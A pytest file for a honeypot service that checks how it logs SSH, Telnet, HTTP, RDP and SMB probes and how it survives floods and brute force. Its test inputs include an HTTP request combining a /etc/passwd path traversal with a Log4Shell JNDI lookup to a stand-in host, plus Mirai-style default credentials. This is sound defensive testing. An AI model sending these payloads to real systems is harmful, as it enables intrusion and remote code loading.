"""The honeypot sits on a public IP. These tests are mostly about abuse.

Every byte the service reads is chosen by someone trying to break something,
so the failure worth testing for is not compromise but exhaustion: a honeypot
that can be made to stop recording, or to fill its own disk, has failed even
though nothing was breached.

RFC 5737 documentation addresses and loopback only.
"""
from __future__ import annotations

import json
import socket
import time

import pytest

from honeypot.record import MAX_CREDENTIALS, MAX_PAYLOAD_BYTES, Observation
from honeypot.service import Honeypot


@pytest.fixture
def honeypot(tmp_path):
    hp = Honeypot(str(tmp_path / "honeypot.ndjson"), host="127.0.0.1")
    yield hp
    hp.stop()


def _records(hp):
    with open(hp.log.path, encoding="utf-8") as handle:
        return [json.loads(line) for line in handle if line.strip()]


def _connect(port, timeout=5):
    return socket.create_connection(("127.0.0.1", port), timeout=timeout)


def _settle(hp, expected, timeout=8.0):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if hp.log.written >= expected:
            time.sleep(0.3)
            return True
        time.sleep(0.1)
    return False


# ---------------------------------------------------------------------------
# It records what it came to record
# ---------------------------------------------------------------------------

def test_ssh_records_the_client_banner(honeypot):
    """The banner exchange is the whole interaction, and it is enough: a
    real OpenSSH client, `libssh`, `Go` and the Mirai-family scanners all
    announce themselves differently before any cryptography happens."""
    port = honeypot.add(0, "ssh").start()
    sock = _connect(port)
    sock.settimeout(2)
    served = sock.recv(4096)
    sock.sendall(b"SSH-2.0-libssh_0.9.6\r\n")
    time.sleep(0.3)
    sock.close()
    assert _settle(honeypot, 1)

    assert served.startswith(b"SSH-2.0-"), "we must look like an SSH server"
    record = _records(honeypot)[0]
    assert record["service"] == "ssh"
    assert record["detail"]["client_banner"] == "SSH-2.0-libssh_0.9.6"
    assert record["detail"]["phase"] == "banner_exchange"


def test_telnet_records_every_credential_pair(honeypot):
    """Port 23 is where IoT botnets live, and the credential list they walk
    is the fingerprint of the family. Capturing one pair per connection
    would throw away the identifying part."""
    port = honeypot.add(0, "telnet").start()
    tried = [("root", "xc3511"), ("admin", "admin"), ("support", "support")]
    sock = _connect(port)
    sock.settimeout(2)
    for user, password in tried:
        sock.recv(4096)
        sock.sendall(user.encode() + b"\r\n")
        sock.recv(4096)
        sock.sendall(password.encode() + b"\r\n")
        sock.recv(4096)
    sock.close()
    assert _settle(honeypot, 1)

    record = _records(honeypot)[0]
    assert [tuple(c) for c in record["credentials"]] == tried


def test_telnet_negotiation_bytes_do_not_reach_the_credential(honeypot):
    """A client opens with IAC option negotiation. Those bytes landing in a
    username field would turn every record into mojibake."""
    port = honeypot.add(0, "telnet").start()
    sock = _connect(port)
    sock.settimeout(2)
    sock.recv(4096)
    sock.sendall(bytes([255, 253, 24, 255, 253, 32]) + b"root\r\n")
    sock.recv(4096)
    sock.sendall(b"hunter2\r\n")
    time.sleep(0.3)
    sock.close()
    assert _settle(honeypot, 1)

    assert _records(honeypot)[0]["credentials"][0] == ["root", "hunter2"]


def test_http_lifts_the_fields_the_detection_rules_use(honeypot):
    """This is why HTTP matters most: the request shape is exactly what the
    project's existing 95 IPS signatures and 12 Sigma rules were written
    against, so a honeypot request classifies with no new rules at all."""
    port = honeypot.add(0, "http").start()
    sock = _connect(port)
    sock.sendall(
        b"GET /.env?f=../../etc/passwd HTTP/1.1\r\n"
        b"Host: 198.51.100.7\r\n"
        b"User-Agent: ${jndi:ldap://203.0.113.50/a}\r\n\r\n")
    time.sleep(0.3)
    sock.close()
    assert _settle(honeypot, 1)

    detail = _records(honeypot)[0]["detail"]
    assert detail["method"] == "GET"
    assert detail["path"] == "/.env?f=../../etc/passwd"
    assert "jndi:ldap" in detail["user-agent"]


def test_rdp_lifts_the_mstshash_username(honeypot):
    """The one interesting field available before any TLS negotiation."""
    port = honeypot.add(0, "rdp").start()
    sock = _connect(port)
    sock.sendall(b"\x03\x00\x00\x2a%\xe0\x00\x00\x00\x00\x00"
                 b"Cookie: mstshash=Administrator\r\n")
    time.sleep(0.3)
    sock.close()
    assert _settle(honeypot, 1)

    record = _records(honeypot)[0]
    assert record["detail"]["mstshash"] == "Administrator"
    assert record["credentials"] == [["Administrator", ""]]


def test_smb1_is_called_out(honeypot):
    """SMB1 in 2026 is either a very old host or an exploit kit."""
    port = honeypot.add(0, "smb").start()
    sock = _connect(port)
    sock.sendall(b"\x00\x00\x00\x55\xffSMBr\x00\x00\x00\x00")
    time.sleep(0.3)
    sock.close()
    assert _settle(honeypot, 1)

    assert _records(honeypot)[0]["detail"]["dialect"] == "smb1"


# ---------------------------------------------------------------------------
# It survives being attacked
# ---------------------------------------------------------------------------

def test_a_flood_is_counted_honestly_and_not_stored(honeypot):
    """The record must not under-report what arrived.

    A client that streamed 4.9 MB once produced `bytes_received: 2048,
    truncated: false`, because the handler read one buffer and returned and
    nothing looked at what kept coming. An analyst reading that would
    conclude a scanner sent a small request.
    """
    port = honeypot.add(0, "http").start()
    sock = _connect(port, timeout=10)
    sent = 0
    try:
        for _ in range(400):
            sock.sendall(b"A" * 8192)
            sent += 8192
    except OSError:
        pass
    time.sleep(0.3)
    sock.close()
    assert _settle(honeypot, 1, timeout=12)

    record = _records(honeypot)[0]
    assert record["bytes_captured"] <= MAX_PAYLOAD_BYTES
    assert record["bytes_received"] > 10 * MAX_PAYLOAD_BYTES, (
        "what actually arrived must be reported, not just what was kept")
    assert record["truncated"] is True
    assert len(record["payload"]) <= MAX_PAYLOAD_BYTES


def test_truncated_is_false_when_the_payload_is_complete(honeypot):
    """The flag has to be useful in both directions, or it means nothing.
    An earlier definition flagged a connection that dropped six trailing
    bytes; the one before that left a 4.9 MB flood reading false."""
    port = honeypot.add(0, "http").start()
    sock = _connect(port)
    sock.sendall(b"GET /wp-login.php HTTP/1.1\r\nHost: x\r\n\r\n")
    time.sleep(0.3)
    sock.close()
    assert _settle(honeypot, 1)

    record = _records(honeypot)[0]
    assert record["truncated"] is False
    assert record["bytes_received"] == record["bytes_captured"]


def test_concurrent_connections_are_capped(honeypot):
    """A scanner opening thousands of sockets must cost a bounded amount.
    Refused connections are still counted -- a flood is itself the
    observation."""
    listener = honeypot.add(0, "http")
    listener.max_concurrent = 8
    port = listener.start()

    held = []
    for _ in range(60):
        try:
            held.append(_connect(port, timeout=2))
        except OSError:
            break
    time.sleep(1.0)
    for sock in held:
        try:
            sock.close()
        except OSError:
            pass
    time.sleep(1.0)

    assert listener.accepted >= 40
    assert listener.refused > 0, "the cap never engaged"


def test_credentials_are_capped_per_connection(honeypot):
    """A brute-force tool will happily try thousands down one connection."""
    port = honeypot.add(0, "telnet").start()
    sock = _connect(port)
    sock.settimeout(1)
    try:
        for i in range(MAX_CREDENTIALS + 30):
            try:
                sock.recv(4096)
            except OSError:
                pass
            sock.sendall(b"root\r\n")
            try:
                sock.recv(4096)
            except OSError:
                pass
            sock.sendall(f"pw{i}\r\n".encode())
    except OSError:
        pass
    sock.close()
    assert _settle(honeypot, 1, timeout=12)

    assert len(_records(honeypot)[0]["credentials"]) <= MAX_CREDENTIALS


def test_a_handler_that_raises_does_not_kill_the_listener(honeypot, monkeypatch):
    """Everything a handler touches is attacker-controlled. One of them
    raising must cost that connection and nothing else."""
    from honeypot import protocols

    calls = {"n": 0}

    def exploding(sock, observation, read):
        calls["n"] += 1
        if calls["n"] == 1:
            raise RuntimeError("malformed input")
        observation.detail["phase"] = "ok"

    monkeypatch.setitem(protocols.HANDLERS, "http", exploding)
    port = honeypot.add(0, "http").start()

    _connect(port).close()
    time.sleep(0.4)
    _connect(port).close()
    assert _settle(honeypot, 2)

    records = _records(honeypot)
    assert len(records) == 2
    assert records[0]["detail"]["handler_error"] == "RuntimeError"
    assert records[1]["detail"]["phase"] == "ok"


def test_the_record_is_bounded_whatever_is_put_in_it():
    """Serialisation is the last line: even a record built with absurd
    values must not produce an unbounded line on disk."""
    observation = Observation(
        service="http", src_ip="203.0.113.9", src_port=1, dst_port=80,
        time_ms=0,
        payload="A" * 500_000,
        payload_hex="ff" * 500_000,
        credentials=[["u", "p"]] * 5_000,
        detail={f"k{i}": "v" * 5_000 for i in range(500)},
    )
    line = observation.to_json()
    assert len(line) < 32_000, f"record serialised to {len(line)} bytes"
    assert len(json.loads(line)["credentials"]) == MAX_CREDENTIALS
